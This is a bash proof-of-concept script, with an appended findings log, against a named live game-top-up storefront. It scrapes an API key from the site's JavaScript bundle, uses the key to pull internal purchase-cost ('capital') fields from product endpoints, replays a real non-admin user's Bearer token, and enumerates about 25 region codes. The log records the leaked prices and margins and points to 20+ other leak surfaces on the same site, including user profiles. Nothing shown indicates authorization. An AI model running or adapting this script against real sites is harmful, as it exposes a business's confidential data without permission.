#!/usr/bin/env bash
# hsagamestore.com GET /api/products/{code} 内部进货价 capital 泄露 —— 只读复现
# 关联：kb#808（同一 X-API-Key 的其它业务数据面）；本条差异 = 泄露字段为 cost（capital）+ 全 region code 扩散。
# 只读：全程 GET，不下单/不用券/不核销。

set -u
BASE="${BASE:-https://hsagamestore.com}"
UA="${ARTEX_UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36}"

# ---------- 0) 现取前端 bundle 里的 64 位 X-API-Key（随构建轮换，禁止抄死值） ----------
JS=$(curl -sS --noproxy '*' -4 -A "$UA" "$BASE/" \
     | grep -oE '/simg/[^"]*web2\.app\.[0-9a-f]+\.js' | head -1)
echo "[*] bundle = $JS"
curl -sS --noproxy '*' -4 -A "$UA" "$BASE$JS" -o app.js
K=$(grep -oE '[0-9a-f]{64}' app.js | head -1)
echo "[*] X-API-Key = ${K:0:8}...${K: -4}  (app.js 内同形态出现 $(grep -oE '[0-9a-f]{64}' app.js | wc -l) 处)"

# ---------- 1) 三态基线（顺序不能改，否则无法排除边缘伪造 200） ----------
echo "--- 基线 ---"
curl -sS --noproxy '*' -4 -A "$UA" -o /dev/null -w 'no-key  /api/store-status      : %{http_code} %{size_download}B\n' "$BASE/api/store-status"
curl -sS --noproxy '*' -4 -A "$UA" -o /dev/null -w 'no-key  /api/zz-nope-79744x    : %{http_code} %{size_download}B\n' "$BASE/api/zz-nope-79744x"
curl -sS --noproxy '*' -4 -A "$UA" -o /dev/null -w 'no-key  /api/products/mlbb_umum: %{http_code} %{size_download}B\n' "$BASE/api/products/mlbb_umum"

# ---------- 2) 主判据：key-only 读 internal cost ----------
echo "--- key-only ---"
curl -sS --noproxy '*' -4 -A "$UA" -H "X-API-Key: $K" \
     "$BASE/api/products/mlbb_umum" -o mlbb_keyonly.json \
     -w 'key-only /api/products/mlbb_umum: %{http_code} %{size_download}B\n'
md5sum mlbb_keyonly.json

python3 - <<'PY'
import json
d = json.load(open('mlbb_keyonly.json'))
items = d.get('items') or (d.get('data') or {}).get('items') or []
nz = [i for i in items if i.get('capital')]
sp = sum(i.get('price', 0) or 0 for i in items)
sc = sum(i.get('capital', 0) or 0 for i in items)
print(f"[*] items={len(items)} capital非零={len(nz)}")
for i in items[:3]:
    print("    ", json.dumps({k: i.get(k) for k in ('name','price','capital','sku')}, ensure_ascii=False))
ratio = round((sp-sc)/sp*100, 1) if sp else 'n/a'
print(f"[*] Σprice={sp} Σcapital={sc} 毛利率={ratio}%")
print(f"[*] 全部 price!=capital: {all(i.get('price') != i.get('capital') for i in items if i.get('capital'))}")
PY

# ---------- 3) 证伪②：需要 admin 吗？用任意真非管理员 Bearer 重放，比 md5 ----------
#    相同 ⇒ 无 admin 门、Bearer 零增益。
# TOKEN='<uid=... 非管理员账号的 Bearer>'
# curl -sS --noproxy '*' -4 -A "$UA" -H "X-API-Key: $K" -H "Authorization: Bearer $TOKEN" \
#      "$BASE/api/products/mlbb_umum" -o mlbb_bearer.json && md5sum mlbb_bearer.json   # 应与上面同 md5

# ---------- 4) 对照：后台定价口判权在位（证明是产品目录口字段级漏判，不是全站无鉴权） ----------
echo "--- admin 对照 ---"
curl -sS --noproxy '*' -4 -A "$UA" -H "X-API-Key: $K" "$BASE/api/admin/price_list" \
     -w '\n[key-only] %{http_code} %{size_download}B\n'

# ---------- 5) 扩散面：同口枚举 region code，统计非零 capital ----------
#    注意：mlbb_global / ff_global / genshin / roblox 该字段为 0；
#          pubg / hok / magic_chess / playstation_us 回 items:[]。属分档差异，不能据此否定本条。
echo "--- region code 扩散 ---"
for C in mlbb_umum mlbb_my mlbb_sg mlbb_ph mlbb_br mlbb_th mlbb_id mlbb_vn mlbb_tr mlbb_ru \
         pubg_umum ff_thai ff_member heartopia wwm blood_strike sword_of_justice \
         steam itunes google_play xbox minecraft garena razer unipin; do
  curl -sS --noproxy '*' -4 -A "$UA" -H "X-API-Key: $K" "$BASE/api/products/$C" -o "resp_$C.json"
  python3 - "$C" "resp_$C.json" <<'PY'
import sys, json
c, f = sys.argv[1], sys.argv[2]
try:
    d = json.load(open(f))
except Exception:
    print(f"  {c:20s} non-json")
    raise SystemExit
items = d.get('items') or []
nz = [i for i in items if i.get('capital')]
print(f"  {c:20s} items={len(items):4d} capital非零={len(nz):4d}")
PY
done

echo
echo "[结论] 若 (2) 中 items 非空、capital 非零且 price!=capital，"
echo "       且 (3) 的 md5 与 key-only 相同、(4) admin 口回 Not Admin，"
echo "       则产品目录接口在字段级把内部进货成本下发给了任何持公开静态 key 的匿名者。"


# ============================================================================
# 实测记录（2026-11-11 10:4xZ，task#175 / finding_id=1919，verified/confirmed）
# 本机 IPv4 直连（requests trust_env=False、proxies={}、socket 锁 AF_INET），UA=$ARTEX_UA，
# X-API-Key 从线上 /simg/w2/web2.app.90bfd0ba35.js 现取（bundle 内 26 处一致）。
#
# 三态（同一时刻）：
#   GET /api/store-status           无 key → 200 / 96B  {"success":true,...}
#   GET /api/zz-nope-79744x         无 key → 404 / 22B  {"detail":"Not Found"}
#   GET /api/products/mlbb_umum     无 key → 403 / 50B  {"detail":"Access Denied. Invalid Authorization."}
#   GET /api/products/mlbb_umum     带 key → 200 / 59510B
#
# 泄露字段（items[] 每项含 name/price/old_price/sku/capital/sold）：
#   {"name":"3 Diamond","price":500,"capital":395,"sku":"dia-3"}
#   {"name":"5 Diamond","price":450,"capital":381,"sku":"dia-5"}
#   {"name":"5408 Diamond + Starlight Member","price":433800,"capital":383854,...}
#   mlbb_umum 388/388 项 capital 非零；Σprice=82,811,250 Ks / Σcapital=73,172,425 Ks
#   ⇒ 全店毛利率 11.6% 可直接由该响应算出；最小毛利项仅 69 Ks（5 Diamond 450−381）。
#
# Bearer 零增益：带 uid=683118146（真非管理员，/api/app/login 200）的 Bearer 重放 →
#   同样 200 / 59510B，md5 与 key-only 逐字节相同（534b5e96f9…）。
#
# 后台判权对照：GET /api/admin/price_list（key-only 与 Bearer 均）→ 200 / 39B
#   {"success":false,"message":"Not Admin"}。
#
# 静态契约互证（web2.app.90bfd0ba35.js）：
#   30930-31058  admin 侧 deal 面板走 /api/admin/price_list 拉 capital（判权在位）；
#   30990        同一面板又用 /api/products/{code} 的 x.capital 兜底
#   ⇒ 成本价本应只在 admin 面出现，被产品目录口一并下发。
#   前端把该字段标为「အရင်း（进货价）」，且只在 window.__mlIsAdm() 为真时渲染利润。
#
# 证伪条件（均已实测否定）：
#   ① capital 是卖价复本 → 388 项全部 price≠capital（差 69 ~ 23 万 Ks）；
#   ② 需要 admin 身份 → 非管理员 Bearer 响应 md5 与 key-only 逐字节一致；
#   ③ 200 是 WAF 伪造 → 同刻随机路径 404/22B、无 key 同路径 403/50B，三态互异；
#   ④ capital 属公开定价设计 → 静态互证：前端标注进货价且仅 admin 渲染利润。
#
# 危害边界（如实标注，勿升级）：只读、无写侧；响应不含 sn / 兑换码 / 订单码 / 用户身份。
#   泄露面是定价策略与供应商成本结构（可推算每档毛利与加价率），属商业机密面 → medium。
#
# 同站其它面（勿重复劳动）：kb#808 已覆盖 /api/* 的券池 / 成交流水 / 价格表 / 用户画像等 20+ 只读面，
#   取 key 的方法与 baseline 判据完全一致；本条只需聚焦 capital 字段本身。
# ============================================================================